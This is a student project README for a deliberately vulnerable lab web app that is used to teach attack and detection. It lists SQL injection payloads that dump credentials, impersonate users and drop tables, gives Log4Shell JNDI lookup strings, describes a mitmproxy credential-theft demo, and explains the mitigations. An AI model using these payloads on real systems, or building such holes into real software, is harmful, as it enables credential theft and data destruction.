# Group Project - Monitor a Web App and Detect Attacks

Final project for CS 457/557 exploring how to attack and defend a small web application environment.

## BBS
The basic bulletin board app is implemented.

Build with `docker compose build bbs` and run with `docker compose up`.

The app is available at http://localhost:5080 or https://localhost:5443.

### Database Schema
Store posts in db as
id (pk), uid (fk -> users.id), content

Store users in db as
id (pk), username, password

### Apache Kafka Integration
When a post is written to the database, it is also published to Apache Kafka so other services can consume new messages. The post is published as a JSON string:

```json
{'user': '<USERNAME>', 'body': '<POST CONTENT>'}
```

### Vulnerabilities
The username and password are stored in a plaintext cookie, which makes MitM attacks easy. 

The post creation process is subject to SQL injection.

## SQL Injection Demonstration and Prevention  
`CWE-89: Improper Neutralization of Special Elements used in an SQL Command`

The `/post` endpoint is vulnerable to SQL injection when `FIX_SQLI` is set to `FALSE` (default).

#### Test Payloads (Submit via `/post` while logged in)
1. **Exfiltrate `users` table into the public message board:**
   ```sql
   hello'); INSERT INTO posts (uid, content) SELECT id, username || ':' || password FROM users; --

2. **Post a message as someone else:**
    ```sql
    This account is hacked'); UPDATE posts SET uid = (SELECT id FROM users WHERE username = 'bob') WHERE id = (SELECT MAX(id) FROM posts); -- 

3. **Delete a specific post by ID:**
    ```sql
    ok'); DELETE FROM posts WHERE id = 1; --

4. **Delete a specific user and their posts:**
    ```sql
    ok'); DELETE FROM posts WHERE uid = (SELECT id FROM users WHERE username = 'bob'); DELETE FROM users WHERE username = 'bob'; --

5. **Drop the posts table:**
    ```sql
    bye'); DROP TABLE posts; --

6. **Drop the users table:**
    ```sql
    bye'); DROP TABLE users CASCADE; --

7. **Second order SQLI attack using username:**
    ```sql
    x' UNION SELECT id FROM users WHERE username='admin' --
    or
    a'; UPDATE users SET password='hacked' WHERE username='admin'; SELECT 1; --
    
### Mitigation
Setting `FIX_SQLI` to `TRUE` uses safe versions of the post function that are immune to SQL injection. 
This is achieved using parameterized queries.

## MitM Credential Stealing Demonstration and Mitigation
Usernames and passwords are sent in cleartext when `SECURE_AUTH` is set to `FALSE` (default).

### Demonstration
The "attacker" connects to the mitmproxy instance on port 8001, and can inspect all traffic
on port 8000. The normal HTTP endpoint is on 5080, and the HTTPS endpoint is on 5443.
MitM proxy will respond to HTTP and HTTPS, but it will have the wrong certificate.

Inspecting any authenticated connection to the server will reveal the user's credentials in
plaintext in the cookies.

### Mitigation
Setting `SECURE_AUTH` to `TRUE` passes a salted hash of the password that expires every 5 minutes.
This does not entirely prevent session stealing, but it limits it to a given period of time.
Using TLS, a user can verify that they are on the legitimate site by checking the certificate.

## Message Publisher
A small service that publishes new BBS posts via WebSocket to provide live updates to clients. Build with `docker compose build message-publisher` and run with `docker compose up`.

The service hosts a small web page at http://localhost:8080 that connects to the WebSocket and updates dynamically as messages are received. 

### Apache Kafka Integration
The Message Publisher service consumes messages from the `messages` topic in the Kafka message broker. These messages are pushed to the WebSocket.

### Vulnerabilities
The service uses old Spring Boot 2.4.13, Log4J 2.13.3, and related libraries. The Log4J library is vulnerable to [CVE-2021-44228](https://nvd.nist.gov/vuln/detail/cve-2021-44228), commonly referred to Log4Shell. To make the app exploitable, the username and content for each BBS post is logged. An attacker could include JNDI message lookup substitutions in their posts.

#### Precursor to Log4Shell - Cause a DNS lookup or LDAP query

To cause warnings in the Message Publisher service logs, follow the console log with the command `docker compose logs -f message-publisher` and create new BBS posts that include messages like `${jndi:ldap://127.0.0.1}` or `${jndi:dns://127.0.0.1/example.com}`. Stack traces should be printed to the logs as Log4J attempts to connect to LDAP or DNS.

If you include a valid DNS server in a BBS post like `${jndi:dns://8.8.8.8/google.com}` or `${jndi:dns://1.1.1.1/cloudflare.com}`, the log entry will include the classname and hashcode of a Java `DnsContext` object as Java is trying to make a DNS query. An attacker could direct DNS queries to their own server as a way of scanning for vulnerable services.

### Note on AI Usage
Microsoft Copilot chat, provide by Clarkson as a part of Office 365, was used to generate most of the Message Publisher service and the included "BBS Messages" web page. Modifications were made to use older libraries and Java 8 and to insert a vulnerable logging statement.

## Network Diagram

```mermaid
flowchart LR
    c(Users)
    a[Attacker]
    subgraph frontend["Frontend services"]
        nginx["nginx"]
        bbs["BBS"]
        mp["Message Publisher"]
    end
    subgraph backend["Backend services"]
        p["PostgreSQL"]
        k["Apache Kafka"]
    end
    subgraph "Attacker's Infrastructure"
        mitm["mitmproxy"]
    end
    a ---|"HTTPS - 8001\n(Attacker Interface)"| mitm
    c ---|"HTTP/HTTPS - 8000"| mitm
    c ---|"HTTP - 5080\nHTTPS - 5443"| nginx
    c ---|"HTTP/WS\nPort 8080"| mp
    mitm ----|"HTTP\nPort 5000"| bbs
    nginx ---|"HTTP\nPort 5000"| bbs
    bbs <--->|"Port 5432"| p
    bbs --->|"Port 9092"| k
    mp <---|"Port 9092"| k
```

## Software Sequence Diagrams

### BBS

#### Logged in User - Create a New Post

```mermaid
sequenceDiagram
    participant C1 as BBS Client
    participant B as BBS Service
    participant P as PostgreSQL
    participant K as Apache Kafka
    C1->>B: Browse to /post
    B->>B: Render post page
    B->>C1: Return post page
    C1->>B: Create new post
    B->>P: Store post
    B->>K: Publish post to message broker
    B->>C1: Redirect to main page
    C1->>B: Request main page
    B->>P: Get all posts
    P->>B: Return posts
    B->>P: Get current user
    P->>B: Return user
    B->>B: Validate user
    B->>B: Render main page
    B->>C1: Return main page
```

### Message Publisher

#### View New Posts

```mermaid
sequenceDiagram
    participant C2 as BBS Message Publisher Client
    participant M as Message Publisher Service
    participant K as Apache Kafka
    M->>K: Subscribe to "messages" topic
    C2->>M: Browse to /
    C2->>M: Connect to WebSocket
    K->>M: New message posted to "messages" topic
    M->>M: Forward message from Kafka consumer to WebSocket broker
    M->>C2: Send WebSocket message
    C2->>C2: Process WebSocket message
    C2->>C2: Update list of displayed messages
```
How to Run Wazuh in Docker for SIEM article
https://oneuptime.com/blog/post/2026-02-08-how-to-run-wazuh-in-docker-for-siem/view

--------------------------------------------------------------------------------------------------------------

--------------------------------------------------------------------------------------------------------------------
What Wazuh Brings to the Table
Wazuh started as a fork of OSSEC and has evolved into a comprehensive security platform. It consists of three main components:

    Wazuh Manager - the central server that receives and analyzes data from agents
    Wazuh Indexer - an OpenSearch-based search engine that stores alerts and events
    Wazuh Dashboard - a web interface built on OpenSearch Dashboards for visualization
Agents run on monitored endpoints and send log data, file integrity information, and system inventory to the manager. 
The manager processes this data against rulesets and generates alerts that get stored in the indexer and displayed on the dashboard.